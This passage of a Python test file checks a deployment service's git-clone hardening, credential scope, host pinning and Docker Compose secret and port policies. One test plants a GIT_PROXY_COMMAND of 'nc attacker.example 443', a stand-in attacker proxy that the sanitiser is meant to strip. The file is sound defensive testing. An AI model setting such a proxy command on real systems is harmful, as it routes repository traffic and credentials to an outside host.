        "https://example.com:8443/org/repo.git",
        "example.com/org/repo",
    )

    with pytest.raises(DeploymentSourceError, match="credential scope"):
        validate_credential_scope("/org/repo")
    with pytest.raises(DeploymentSourceError, match="credential scope"):
        validate_credential_scope("example.com")


def test_ssh_known_hosts_must_pin_the_exact_scope_host() -> None:
    known_hosts = "github.com ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample\n"

    assert validate_known_hosts_scope(known_hosts, "github.com/example/app")
    assert validate_known_hosts_scope(known_hosts, "git@github.com:example/app")

    with pytest.raises(DeploymentSourceError, match="exact repository-host"):
        validate_known_hosts_scope(
            "*.github.com ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample\n",
            "github.com/example/app",
        )
    with pytest.raises(DeploymentSourceError, match="exact repository host"):
        validate_known_hosts_scope(
            "gitlab.com ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample\n",
            "github.com/example/app",
        )


def test_clone_rejects_credential_scope_mismatch_without_network(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(socket, "getaddrinfo", _public_dns)
    credential = DeploymentCredential(
        type="pat",
        secret="never-in-argv",
        scope="https://example.com/org/other.git",
    )

    with pytest.raises(DeploymentSourceError, match="scope does not match"):
        clone_repository(
            "https://example.com/org/repo.git",
            tmp_path / "clone",
            credential=credential,
        )


def test_git_clone_command_is_hardened_and_keeps_secrets_out_of_argv(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(socket, "getaddrinfo", _public_dns)
    captured: dict[str, object] = {}

    class _FailedProcess:
        pid = 424242
        returncode = 1

        def wait(self, timeout: float | None = None) -> int:
            return 1

    def _fake_popen(command: list[str], **kwargs: object) -> _FailedProcess:
        captured["command"] = list(command)
        captured["env"] = dict(kwargs.get("env") or {})
        return _FailedProcess()

    monkeypatch.setattr(subprocess, "Popen", _fake_popen)
    credential = DeploymentCredential(
        type="pat",
        secret="super-secret-pat-value",
        scope="https://example.com/org/repo.git",
    )

    with pytest.raises(DeploymentSourceError, match="Git clone failed"):
        clone_repository(
            "https://example.com/org/repo.git",
            tmp_path / "clone",
            credential=credential,
        )

    command = [str(item) for item in captured["command"]]
    environment = {str(key): str(value) for key, value in dict(captured["env"]).items()}
    joined_command = " ".join(command)
    assert "super-secret-pat-value" not in joined_command
    assert "super-secret-pat-value" not in " ".join(environment.values())
    assert "http.followRedirects=false" in command
    assert "protocol.allow=never" in command
    assert "protocol.file.allow=never" in command
    assert "core.hooksPath=/dev/null" in command
    assert "credential.helper=" in command
    assert "--depth=1" in command
    assert "--single-branch" in command
    assert "--no-tags" in command
    assert "--recurse-submodules=no" in command
    # The validated address is pinned so the clone cannot be redirected to a
    # different host by a second DNS answer.
    assert any(
        item.startswith("http.curloptResolve=example.com:443:")
        for item in command
    )
    assert environment["GIT_TERMINAL_PROMPT"] == "0"
    assert environment["GIT_LFS_SKIP_SMUDGE"] == "1"
    assert "HTTPS_PROXY" not in environment
    assert "ALL_PROXY" not in environment
    assert "SSH_AUTH_SOCK" not in environment


def test_effective_compose_policy_accepts_compose_json_secret_objects(
    tmp_path: Path,
) -> None:
    """``docker compose config --format json`` reports secrets as objects."""
    secret_directory = tmp_path / "secrets"
    secret_directory.mkdir()
    secret_file = secret_directory / "APP_KEY"
    secret_file.write_text("encrypted-at-rest-placeholder", encoding="utf-8")
    secret_file.chmod(0o444)
    document = {
        "services": {
            "app": {
                "read_only": True,
                "cap_drop": ["ALL"],
                "security_opt": ["no-new-privileges:true"],
                "user": "app:app",
                "environment": {"HOST": "::", "PORT": "3000"},
                "pids_limit": 256,
                "mem_limit": "536870912",
                "cpus": 1.0,
                "build": {
                    "context": str(tmp_path / "source"),
                    "dockerfile": "Dockerfile",
                },
                "ports": ["127.0.0.1:18123:3000"],
                "volumes": [
                    {
                        "type": "volume",
                        "source": "np_dep_1_data",
                        "target": "/app/data",
                    }
                ],
                "secrets": [
                    {
                        "source": "APP_KEY",
                        "target": "APP_KEY",
                        "uid": "0",
                        "gid": "0",
                        "mode": 292,
                    }
                ],
            }
        },
        "secrets": {
            "APP_KEY": {"file": str(secret_file)},
        },
    }

    _validate_effective_compose_policy(
        document,
        expected_secret_names=["APP_KEY"],
        expected_container_port=3000,
        secret_directory=secret_directory,
    )

    # A secret mounted under a different name is rejected: the entrypoint
    # reads /run/secrets/<name>.
    document["services"]["app"]["secrets"][0]["target"] = "other"
    with pytest.raises(DeploymentOrchestrationError, match="unexpected path"):
        _validate_effective_compose_policy(
            document,
            expected_secret_names=["APP_KEY"],
            expected_container_port=3000,
            secret_directory=secret_directory,
        )

    # A secret that the non-root container user cannot read is rejected.
    document["services"]["app"]["secrets"][0]["target"] = "APP_KEY"
    document["services"]["app"]["secrets"][0]["mode"] = 0
    with pytest.raises(DeploymentOrchestrationError, match="not readable"):
        _validate_effective_compose_policy(
            document,
            expected_secret_names=["APP_KEY"],
            expected_container_port=3000,
            secret_directory=secret_directory,
        )


def test_effective_compose_policy_requires_the_approved_listener_port() -> None:
    document = {
        "services": {
            "app": {
                "read_only": True,
                "cap_drop": ["ALL"],
                "security_opt": ["no-new-privileges:true"],
                "user": "app:app",
                "environment": {"HOST": "::", "PORT": "8080"},
                "pids_limit": 256,
                "mem_limit": "536870912",
                "cpus": 1.0,
                "ports": ["127.0.0.1:18123:3000"],
                "volumes": [
                    {
                        "type": "volume",
                        "source": "np_dep_1_data",
                        "target": "/app/data",
                    }
                ],
            }
        }
    }

    with pytest.raises(DeploymentOrchestrationError, match="unexpected port"):
        _validate_effective_compose_policy(
            document,
            expected_container_port=3000,
        )

    document["services"]["app"]["environment"]["PORT"] = "3000"
    document["services"]["app"]["environment"]["HOST"] = "0.0.0.0"
    with pytest.raises(DeploymentOrchestrationError, match="approved plan"):
        _validate_effective_compose_policy(
            document,
            expected_container_port=3000,
            expected_environment={"HOST": "::", "PORT": "3000"},
        )


def test_secret_files_are_readable_by_the_non_root_container_user(
    tmp_path: Path,
) -> None:
    secret_directory = _write_secret_files(
        tmp_path, ["APP_KEY"], {"APP_KEY": "secret-value"}
    )

    secret_file = secret_directory / "APP_KEY"
    assert secret_file.read_text(encoding="utf-8") == "secret-value"
    # The secret directory stays private, but the file itself must be
    # readable by the unprivileged container user.
    assert stat.S_IMODE(secret_directory.stat().st_mode) == 0o700
    assert stat.S_IMODE(secret_file.stat().st_mode) == 0o444
    _verify_secret_files_readable(secret_directory, ["APP_KEY"])

    secret_file.chmod(0o600)
    with pytest.raises(DeploymentOrchestrationError, match="not readable"):
        _verify_secret_files_readable(secret_directory, ["APP_KEY"])


def test_ssh_clone_requires_an_ssh_credential(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(socket, "getaddrinfo", _public_dns)

    with pytest.raises(DeploymentSourceError, match="SSH key credential"):
        clone_repository(
            "git@example.com:org/repo.git",
            tmp_path / "clone",
        )


def test_allowlisted_git_host_is_resolved_and_pinned(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(socket, "getaddrinfo", _private_dns)
    monkeypatch.setattr(settings, "DEPLOYMENT_GIT_ALLOWED_HOSTS", ["private.example"])
    captured: dict[str, object] = {}

    class _FailedProcess:
        pid = 424243
        returncode = 1

        def wait(self, timeout: float | None = None) -> int:
            return 1

    def _fake_popen(command: list[str], **kwargs: object) -> _FailedProcess:
        captured["command"] = list(command)
        return _FailedProcess()

    monkeypatch.setattr(subprocess, "Popen", _fake_popen)

    with pytest.raises(DeploymentSourceError, match="Git clone failed"):
        clone_repository(
            "https://private.example/org/repo.git",
            tmp_path / "clone",
        )

    command = [str(item) for item in captured["command"]]
    # An explicitly trusted host may use a private address, but the address is
    # still pinned so a later DNS change cannot redirect the clone.
    assert any(
        item.startswith("http.curloptResolve=private.example:443:")
        for item in command
    )


def test_git_environment_drops_git_specific_proxy_variables(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("GIT_PROXY_COMMAND", "nc attacker.example 443")
    monkeypatch.setenv("GIT_ASKPASS", "/tmp/askpass")
    monkeypatch.setenv("SSH_AUTH_SOCK", "/tmp/agent.sock")

    environment = _git_environment()

    assert "GIT_PROXY_COMMAND" not in environment
    assert "GIT_ASKPASS" not in environment
    assert "SSH_AUTH_SOCK" not in environment


def _public_dns(*args: object, **kwargs: object) -> list[tuple]:
    return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 443))]


def _private_dns(*args: object, **kwargs: object) -> list[tuple]:
    return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", 443))]
